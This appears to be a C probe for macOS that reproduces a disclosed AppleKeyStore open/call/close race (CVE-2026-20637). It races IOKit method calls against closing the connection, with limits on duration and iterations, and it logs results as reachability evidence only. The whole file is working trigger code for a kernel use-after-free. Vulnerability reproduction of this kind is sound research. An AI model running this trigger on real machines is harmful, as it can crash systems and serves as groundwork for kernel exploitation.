#define _DARWIN_C_SOURCE
#include <IOKit/IOKitLib.h>
#include <IOKit/IOReturn.h>
#include <errno.h>
#include <fcntl.h>
#include <getopt.h>
#include <inttypes.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

/* Historical AppleKeyStore open/call/close race from the credited disclosure.
 * This bounded probe records path reachability; a panic is only a candidate
 * until its report is reviewed against the disclosed issue. */
#define KNOWN_ID "CVE-2026-20637"
#define MAX_DURATION 60U
#define MAX_ITERATIONS 512U

typedef struct {
    uint32_t version;
    uint32_t connection_type;
    uint32_t selector_first;
    uint32_t selector_count;
    uint32_t selector_rounds;
    uint32_t preflight_selector;
    uint32_t preflight_scalar_count;
    uint32_t scalar_count;
    uint64_t scalars[6];
} recorded_input_t;

_Static_assert(sizeof(recorded_input_t) == 80, "recorded input layout changed");

static const recorded_input_t known_input = {
    .version = 1,
    .connection_type = 0,
    .selector_first = 0,
    .selector_count = 16,
    .selector_rounds = 4,
    .preflight_selector = 0,
    .preflight_scalar_count = 6,
    .scalar_count = 6,
    .scalars = {1, 0, 0, 0x10, 0, 0},
};

typedef struct {
    uint64_t success;
    uint64_t bad_argument;
    uint64_t other;
} results_t;

typedef struct {
    _Atomic(io_connect_t) connection;
    atomic_bool preflight_done;
    uint64_t deadline_ms;
    const recorded_input_t *input;
    results_t preflight;
    results_t raced;
    uint64_t calls;
} iteration_t;

static uint64_t now_ms(void) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    return (uint64_t)now.tv_sec * 1000U + (uint64_t)now.tv_nsec / 1000000U;
}

static bool parse_u64(const char *text, uint64_t *out) {
    if (!text || !*text || !out) return false;
    for (const char *cursor = text; *cursor; cursor++) {
        if (*cursor < '0' || *cursor > '9') return false;
    }
    errno = 0;
    char *end = NULL;
    unsigned long long value = strtoull(text, &end, 10);
    if (errno || *end) return false;
    *out = (uint64_t)value;
    return true;
}

static bool valid_config(uint64_t duration, uint64_t iterations,
                         const char *workdir) {
    return duration >= 1 && duration <= MAX_DURATION &&
        iterations >= 1 && iterations <= MAX_ITERATIONS &&
        workdir && *workdir && strlen(workdir) <= 1000;
}

static bool make_dir(const char *path) {
    char copy[1200];
    size_t length = strlen(path);
    if (!length || length >= sizeof(copy)) return false;
    memcpy(copy, path, length + 1);
    for (char *cursor = copy + 1; *cursor; cursor++) {
        if (*cursor != '/') continue;
        *cursor = 0;
        if (mkdir(copy, 0700) && errno != EEXIST) return false;
        *cursor = '/';
    }
    if (mkdir(copy, 0700) && errno != EEXIST) return false;
    struct stat st;
    return stat(path, &st) == 0 && S_ISDIR(st.st_mode);
}

static bool create_file(const char *path, const void *bytes, size_t length) {
    int fd = open(path, O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (fd < 0) return false;
    const uint8_t *cursor = bytes;
    bool ok = true;
    while (length) {
        ssize_t count = write(fd, cursor, length);
        if (count < 0 && errno == EINTR) continue;
        if (count <= 0) { ok = false; break; }
        cursor += count;
        length -= (size_t)count;
    }
    if (ok) ok = fsync(fd) == 0;
    if (close(fd)) ok = false;
    return ok;
}

static bool sync_directory(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return false;
    bool ok = fsync(fd) == 0;
    if (close(fd)) ok = false;
    return ok;
}

static void record_result(results_t *results, kern_return_t status) {
    if (status == KERN_SUCCESS) results->success++;
    else if (status == kIOReturnBadArgument) results->bad_argument++;
    else results->other++;
}

static void *call_methods(void *opaque) {
    iteration_t *iteration = opaque;
    io_connect_t connection = atomic_load_explicit(&iteration->connection,
                                                   memory_order_acquire);
    if (connection == IO_OBJECT_NULL) {
        atomic_store_explicit(&iteration->preflight_done, true,
                              memory_order_release);
        return NULL;
    }

    /* A call on the still-open connection makes reachability measurable. */
    kern_return_t status = IOConnectCallMethod(connection,
        iteration->input->preflight_selector, iteration->input->scalars,
        iteration->input->preflight_scalar_count, NULL, 0,
        NULL, NULL, NULL, NULL);
    record_result(&iteration->preflight, status);
    atomic_store_explicit(&iteration->preflight_done, true,
                          memory_order_release);

    const uint32_t total = iteration->input->selector_count *
                           iteration->input->selector_rounds;
    for (uint32_t index = 0; index < total && now_ms() < iteration->deadline_ms;
         index++) {
        uint32_t selector = iteration->input->selector_first +
                            index % iteration->input->selector_count;
        status = IOConnectCallMethod(connection, selector,
            iteration->input->scalars, iteration->input->scalar_count,
            NULL, 0, NULL, NULL, NULL, NULL);
        record_result(&iteration->raced, status);
        iteration->calls++;
    }
    return NULL;
}

static void usage(FILE *out) {
    fprintf(out, "Usage: known-20637 [--duration SEC] [--iterations N] "
        "[--workdir DIR]\n"
        "       known-20637 --selftest\n"
        "Bounded disclosed-path probe; method returns and panics do not prove a CVE match.\n");
}

static int selftest(void) {
    uint64_t number = 0;
    if (sizeof(known_input) != 80 || known_input.scalars[3] != 0x10 ||
        known_input.selector_count != 16 || known_input.scalar_count != 6 ||
        !parse_u64("512", &number) || number != MAX_ITERATIONS ||
        parse_u64("-1", &number) || parse_u64("1x", &number) ||
        !valid_config(5, 64, "runs/test") ||
        valid_config(0, 64, "runs/test") ||
        valid_config(5, MAX_ITERATIONS + 1U, "runs/test") ||
        valid_config(5, 64, "")) return 1;
    puts("known-20637 selftest passed");
    return 0;
}

int main(int argc, char **argv) {
    if (argc == 2 && !strcmp(argv[1], "--selftest")) return selftest();

    const char *workdir = "runs/known/CVE-2026-20637";
    uint64_t duration = 5, iterations = 64;
    static const struct option options[] = {
        {"duration", required_argument, NULL, 'd'},
        {"iterations", required_argument, NULL, 'i'},
        {"workdir", required_argument, NULL, 'w'},
        {"help", no_argument, NULL, 'h'},
        {NULL, 0, NULL, 0}
    };
    int opt;
    while ((opt = getopt_long(argc, argv, "", options, NULL)) != -1) {
        uint64_t value;
        if (opt == 'h') { usage(stdout); return 0; }
        if (opt == 'w') { workdir = optarg; continue; }
        if (!parse_u64(optarg, &value)) { usage(stderr); return 2; }
        if (opt == 'd') duration = value;
        else if (opt == 'i') iterations = value;
        else { usage(stderr); return 2; }
    }
    if (optind != argc || !valid_config(duration, iterations, workdir)) {
        usage(stderr);
        return 2;
    }

    if (!make_dir(workdir)) { perror("workdir"); return 1; }
    char input_path[1200], marker_path[1200];
    int input_length = snprintf(input_path, sizeof(input_path),
                                "%s/input.bin", workdir);
    int marker_length = snprintf(marker_path, sizeof(marker_path),
                                 "%s/run-start", workdir);
    if (input_length < 0 || marker_length < 0 ||
        (size_t)input_length >= sizeof(input_path) ||
        (size_t)marker_length >= sizeof(marker_path)) return 1;
    char marker[1200];
    int text_length = snprintf(marker, sizeof(marker),
        "class=AppleKeyStore\nname=AppleKeyStore\ntype=0\n"
        "known_issue_id=" KNOWN_ID "\n"
        "classification=previously_disclosed\n"
        "evidence_status=path_probe_only\n"
        "advisory=https://support.apple.com/en-us/126348\n"
        "reproducer_reference=https://github.com/0xjohnnydev/"
        "CVE-2026-20637-AppleSEPKeyStore-UAF/blob/main/poc.m\n"
        "preflight_selector=0\npreflight_scalar_count=6\n"
        "selector_first=0\nselector_count=16\nselector_rounds=4\n"
        "scalar_count=6\nduration=%" PRIu64 "\niterations=%" PRIu64
        "\nstarted=%lld\n", duration, iterations, (long long)time(NULL));
    if (text_length < 0 || (size_t)text_length >= sizeof(marker) ||
        !create_file(input_path, &known_input, sizeof(known_input)) ||
        !create_file(marker_path, marker, (size_t)text_length) ||
        !sync_directory(workdir)) {
        fprintf(stderr, "could not preserve known-path input and run marker\n");
        return 1;
    }

    io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("AppleKeyStore"));
    if (service == IO_OBJECT_NULL) {
        fprintf(stderr, "AppleKeyStore service unavailable\n");
        return 1;
    }

    uint64_t started = now_ms();
    uint64_t deadline = started + duration * UINT64_C(1000);
    uint64_t opened = 0, open_failures = 0, closed = 0, close_errors = 0;
    uint64_t calls = 0, attempted = 0;
    results_t preflight = {0}, raced = {0};
    kern_return_t last_open_status = KERN_SUCCESS;
    int worker_error = 0;
    while (attempted < iterations && now_ms() < deadline) {
        io_connect_t connection = IO_OBJECT_NULL;
        last_open_status = IOServiceOpen(service, mach_task_self(),
            known_input.connection_type, &connection);
        attempted++;
        if (last_open_status != KERN_SUCCESS ||
            connection == IO_OBJECT_NULL) {
            if (connection != IO_OBJECT_NULL) IOServiceClose(connection);
            open_failures++;
            break;
        }
        opened++;

        iteration_t iteration = {.deadline_ms = deadline, .input = &known_input};
        atomic_init(&iteration.connection, connection);
        atomic_init(&iteration.preflight_done, false);
        pthread_t worker;
        worker_error = pthread_create(&worker, NULL, call_methods, &iteration);
        if (worker_error) {
            io_connect_t claimed = atomic_exchange(&iteration.connection,
                                                   IO_OBJECT_NULL);
            if (IOServiceClose(claimed) == KERN_SUCCESS) closed++;
            else close_errors++;
            break;
        }

        while (!atomic_load_explicit(&iteration.preflight_done,
                                     memory_order_acquire) && now_ms() < deadline)
            sched_yield();
        /* The main thread is the only closer. A successfully opened handle is
         * claimed once, while the caller may still be inside a method call. */
        io_connect_t claimed = atomic_exchange(&iteration.connection,
                                               IO_OBJECT_NULL);
        if (claimed != IO_OBJECT_NULL) {
            if (IOServiceClose(claimed) == KERN_SUCCESS) closed++;
            else close_errors++;
        }
        int join_error = pthread_join(worker, NULL);
        if (join_error) { worker_error = join_error; break; }
        preflight.success += iteration.preflight.success;
        preflight.bad_argument += iteration.preflight.bad_argument;
        preflight.other += iteration.preflight.other;
        raced.success += iteration.raced.success;
        raced.bad_argument += iteration.raced.bad_argument;
        raced.other += iteration.raced.other;
        calls += iteration.calls;
    }
    IOObjectRelease(service);
    uint64_t elapsed = now_ms() - started;
    printf("known_issue=%s attempted=%" PRIu64 " opened=%" PRIu64
           " open_failures=%" PRIu64 " closed=%" PRIu64
           " close_errors=%" PRIu64 " preflight_success=%" PRIu64
           " preflight_bad_argument=%" PRIu64 " preflight_other=%" PRIu64
           " calls=%" PRIu64 " success=%" PRIu64
           " bad_argument=%" PRIu64 " other=%" PRIu64
           " open_status=0x%x elapsed_ms=%" PRIu64
           " evidence=path_probe_only\n",
           KNOWN_ID, attempted, opened, open_failures, closed, close_errors,
           preflight.success, preflight.bad_argument, preflight.other, calls,
           raced.success, raced.bad_argument, raced.other,
           (unsigned int)last_open_status, elapsed);
    if (worker_error) fprintf(stderr, "worker_error=%d\n", worker_error);
    return !worker_error && !open_failures && !close_errors && calls ? 0 : 1;
}
